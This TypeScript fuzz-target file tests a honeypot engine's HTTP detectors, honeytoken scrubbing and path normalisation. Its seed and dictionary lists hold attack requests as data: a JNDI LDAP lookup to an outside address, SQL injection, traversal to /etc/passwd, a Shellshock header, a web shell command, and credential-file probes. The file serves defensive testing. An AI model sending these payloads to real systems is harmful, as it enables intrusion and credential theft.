/**
 * The HTTP request path: the engine's `evaluate()` with every default detector, a honeytoken
 * registry, and path normalisation on its own.
 *
 * An input is a request written out the way it crosses the wire (`METHOD target`, header lines,
 * a blank line, a body), so the mutator can damage any part of it, including the framing, and
 * the target reads it back leniently into `RequestFacts`.
 */
import { HoneypotEngine } from "../../../src/core.js";
import { defaultDetectors } from "../../../src/detectors/index.js";
import { honeytokenDetector } from "../../../src/detectors/honeytoken.js";
import { tokenFingerprint, sha256Hex } from "../../../src/honeytokens/matcher.js";
import { MemoryHoneytokenRegistry } from "../../../src/honeytokens/registry.js";
import type { HoneytokenRecord } from "../../../src/honeytokens/types.js";
import { normalizePath, parseQuery, pathOf } from "../../../src/internal/http.js";
import type { RequestFacts } from "../../../src/detectors/types.js";
import type { HoneypotHit } from "../../../src/types.js";
import { check, type FuzzTarget, hash32, mutate } from "../harness.js";

/** Planted tokens with fixed material, so an input that replays one is reproducible. */
export const FUZZ_TOKENS = {
  aws: "AKIAFUZZFUZZFUZZ0001",
  database: "Fz9pQ2mW7vX4kL8nR3tY",
  bearer: `hp_${"F".repeat(16)}${"z".repeat(16)}`,
  url: "fuzzurltoken0001",
} as const;

function record(id: string, kind: HoneytokenRecord["kind"], match: HoneytokenRecord["match"], material: string): HoneytokenRecord {
  const now = "2026-01-01T00:00:00.000Z";
  return {
    id,
    kind,
    match,
    ...(match === "sha256" ? { sha256: sha256Hex(material) } : { value: material }),
    fingerprint: tokenFingerprint(material),
    location: "fuzz",
    createdAt: now,
    status: "active",
    uses: 0,
    updatedAt: now,
  };
}

export function fuzzTokenRecords(): HoneytokenRecord[] {
  return [
    record("ht-aws", "aws", "substring", FUZZ_TOKENS.aws),
    record("ht-db", "database", "substring", FUZZ_TOKENS.database),
    record("ht-bearer", "bearer", "sha256", FUZZ_TOKENS.bearer),
    record("ht-url", "url", "path", FUZZ_TOKENS.url),
  ];
}

const SEEDS = [
  "GET /.env HTTP/1.1\nHost: example.com\nUser-Agent: curl/8.4.0\nAccept: */*\n\n",
  "GET /wp-login.php?redirect_to=http%3A%2F%2Fevil.example%2F HTTP/1.1\nHost: example.com\nUser-Agent: Mozilla/5.0 (Windows NT 10.0) Chrome/120\n\n",
  "POST /api/graphql HTTP/1.1\nHost: example.com\nContent-Type: application/json\n\n{\"query\":\"query{__schema{types{name}}}\"}",
  "POST /login HTTP/1.1\nHost: example.com\nContent-Type: application/x-www-form-urlencoded\n\nusername=admin&password=' OR 1=1--&__proto__[x]=1",
  "GET /search?q=${jndi:ldap://203.0.113.9/a}&id=1%20UNION%20SELECT%201 HTTP/1.1\nHost: example.com\nUser-Agent: sqlmap/1.7\nX-Forwarded-For: 10.0.0.1\n\n",
  "GET /..%2f..%2f..%2fetc%2fpasswd HTTP/1.1\nHost: 169.254.169.254\nReferer: file:///etc/passwd\n\n",
  "PROPFIND /%2e%2e/%252e%252e/admin/ HTTP/1.1\nHost: example.com\nTransfer-Encoding: chunked\nTransfer-Encoding: identity\n\n",
  "GET http://example.com/a//b/./c/../d HTTP/1.1\nHost: other.example\nCookie: session=eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9.\n\n",
  `GET /t/${FUZZ_TOKENS.url} HTTP/1.1\nHost: example.com\nUser-Agent: python-requests/2.31\n\n`,
  `POST /upload HTTP/1.1\nHost: example.com\nAuthorization: Bearer ${FUZZ_TOKENS.bearer}\n\naws_access_key_id=${FUZZ_TOKENS.aws}\npassword=${FUZZ_TOKENS.database}`,
  `GET /?k=${FUZZ_TOKENS.aws} HTTP/1.1\nHost: example.com\nX-Api-Key: ${FUZZ_TOKENS.database}\n\n${"x".repeat(17000)}${FUZZ_TOKENS.aws}`,
  "GET /shell.php?cmd=system(%27id%27) HTTP/1.1\nHost: example.com\nUser-Agent: () { :; }; /bin/bash -c id\n\nO:8:\"stdClass\":1:{s:1:\"a\";}",
];

const DICTIONARY = [
  "\n", "\n\n", ": ", "?", "&", "=", "%2f", "%2e", "%5c", "%00", "%25", "%u002e", "/./", "/../", "//", "\\", "#",
  "Host: ", "User-Agent: ", "X-Forwarded-For: ", "Content-Type: ", "Cookie: ", "Authorization: Basic ", "Transfer-Encoding: ",
  "http://", "https://", "file://", "gopher://", "/.git/config", "/.aws/credentials", "/actuator/env", "/wp-admin/",
  "$ne", "$where", "{\"$gt\":\"\"}", "<?php", "eval(", "../../../../", "\u0000", "\u202e",
  FUZZ_TOKENS.aws, FUZZ_TOKENS.database, FUZZ_TOKENS.bearer, `/t/${FUZZ_TOKENS.url}`,
];

/** Reads a request written out as text back into facts, accepting whatever it is given. */
export function factsOf(input: string): RequestFacts {
  const split = input.indexOf("\n\n");
  const head = split === -1 ? input : input.slice(0, split);
  const body = split === -1 ? undefined : input.slice(split + 2);
  const lines = head.split("\n");
  const requestLine = lines[0] ?? "";
  const firstSpace = requestLine.indexOf(" ");
  const method = firstSpace === -1 ? requestLine : requestLine.slice(0, firstSpace);
  const rest = firstSpace === -1 ? "/" : requestLine.slice(firstSpace + 1);
  const lastSpace = rest.lastIndexOf(" HTTP/");
  const target = lastSpace === -1 ? rest : rest.slice(0, lastSpace);
  const headers: Record<string, string | string[]> = Object.create(null);
  const rawHeaders: string[] = [];
  for (const line of lines.slice(1)) {
    const colon = line.indexOf(":");
    if (colon <= 0) continue;
    const name = line.slice(0, colon).trim().toLowerCase();
    const value = line.slice(colon + 1).trim();
    rawHeaders.push(line.slice(0, colon), value);
    const existing = headers[name];
    headers[name] = existing === undefined ? value : Array.isArray(existing) ? [...existing, value] : [existing, value];
  }
  let query: Record<string, string>;
  try {
    query = parseQuery(target);
  } catch {
    query = Object.create(null);
  }
  return {
    method,
    path: pathOf(target),
    query,
    headers,
    rawHeaders,
    // A handful of addresses, chosen from the input, so stateful detectors see repeats.
    ip: `198.51.100.${hash32(input) % 8}`,
    body: body === undefined || body === "" ? undefined : body.slice(0, 64 * 1024),
  };
}

/** Every string inside a value, keys included. */
function jsonStrings(value: unknown, out: string[] = []): string[] {
  if (typeof value === "string") out.push(value);
  else if (Array.isArray(value)) for (const item of value) jsonStrings(item, out);
  else if (value !== null && typeof value === "object") {
    for (const [key, item] of Object.entries(value)) {
      out.push(key);
      jsonStrings(item, out);
    }
  }
  return out;
}

interface HttpContext {
  engine: HoneypotEngine;
  errors: Array<{ source: string; error: unknown }>;
  hits: HoneypotHit[];
}

const MATERIAL = [FUZZ_TOKENS.aws, FUZZ_TOKENS.database, FUZZ_TOKENS.url];

/**
 * True when `text` holds the bearer token with the boundaries its generated shape has. A bearer
 * token is held only as a hash, so it can be found (and scrubbed) only where it stands on its own;
 * glued to other letters it is a different string as far as any matcher can tell. One left just
 * beside a replacement marker was glued to the token that marker replaced.
 */
export function hasBearer(text: string): boolean {
  const token = FUZZ_TOKENS.bearer;
  for (let at = text.indexOf(token); at !== -1; at = text.indexOf(token, at + 1)) {
    const before = at === 0 ? "" : text[at - 1]!;
    const rest = text.slice(at + token.length);
    const glued = rest.startsWith("[honeytoken ") || /\[honeytoken [0-9a-f]{12}\]$/.test(text.slice(Math.max(0, at - 26), at));
    if (!/[A-Za-z0-9_]/.test(before) && !/^[A-Za-z0-9]/.test(rest) && !glued) return true;
  }
  return false;
}

export const httpTarget: FuzzTarget<HttpContext> = {
  name: "http",
  description: "The engine's evaluate() with every default detector and a honeytoken registry: paths, queries, headers, bodies, encodings",
  budgetMs: 1_500,
  generate: (rand) => mutate(rand, SEEDS, { dictionary: DICTIONARY, maxLength: 80_000 }),
  async setup() {
    const errors: HttpContext["errors"] = [];
    const hits: HoneypotHit[] = [];
    const registry = new MemoryHoneytokenRegistry();
    for (const token of fuzzTokenRecords()) await registry.add(token);
    const engine = new HoneypotEngine({
      detectors: [...defaultDetectors(), honeytokenDetector({ tokens: [], registry })],
      honeytokens: registry,
      onError: (error, ctx) => errors.push({ source: ctx.source, error }),
      onHit: (hit) => {
        hits.push(hit);
      },
    });
    return { engine, errors, hits };
  },
  async run(input, ctx) {
    ctx.errors.length = 0;
    ctx.hits.length = 0;
    const facts = factsOf(input);
    const result = await ctx.engine.evaluate(facts);
    check(ctx.errors.length === 0, `engine reported an error from ${ctx.errors[0]?.source}: ${String(ctx.errors[0]?.error)}`);
    check(Number.isFinite(result.score) && Number.isFinite(result.totalScore), `non-finite score ${result.score}/${result.totalScore}`);
    check(typeof result.actionId === "string" && result.actionId !== "", "no action chosen");
    check(result.path === normalizePath(facts.path), "result path is not the normalised request path");
    for (const hit of ctx.hits) {
      // A hit a registered token caused must carry none of the registry's material anywhere:
      // it goes to the store, every sink and the dashboard from here.
      if (hit.honeytoken === undefined) continue;
      const json = JSON.stringify(hit);
      for (const material of MATERIAL) check(!json.includes(material), `honeytoken material ${material.slice(0, 6)}… left in a recorded hit`);
      for (const value of jsonStrings(hit)) check(!hasBearer(value), "a bearer honeytoken left in a recorded hit");
    }
  },
};

const PATH_SEEDS = [
  "/", "/a/b/c", "/a//b///c/", "/a/./b/../c", "/../../etc/passwd", "/%2e%2e/%2e%2e/x", "/%252e%252e/x", "/a\\b\\..\\c",
  "http://example.com//x/../y", "//evil.example/x", "/%", "/%zz/%c0%ae%c0%ae/", "/..", "/.", "/a/..", "/%2F%2F", "/;/..;/admin",
];

export const pathTarget: FuzzTarget = {
  name: "path-normalize",
  description: "normalizePath: one decode, slashes collapsed, dot segments resolved, never a throw",
  budgetMs: 250,
  generate: (rand) => mutate(rand, PATH_SEEDS, { dictionary: ["/", "//", ".", "..", "%2e", "%2f", "%5c", "\\", "%25", ";", "?", "#"], maxLength: 16_384 }),
  run(input) {
    const path = normalizePath(input);
    if (/^[a-z][a-z0-9+.-]*:\/\//i.test(input)) {
      check(path === input, "an absolute-form target was changed");
      return;
    }
    check(path.startsWith("/"), `normalised path does not start with "/": ${JSON.stringify(path.slice(0, 80))}`);
    check(!path.includes("//"), `normalised path keeps "//": ${JSON.stringify(path.slice(0, 80))}`);
    check(!path.includes("\\"), "normalised path keeps a backslash");
    check(path === "/" || !path.endsWith("/"), "normalised path keeps a trailing slash");
    const segments = path.split("/");
    check(!segments.includes("..") && !segments.includes("."), `normalised path keeps a dot segment: ${JSON.stringify(path.slice(0, 80))}`);
  },
};
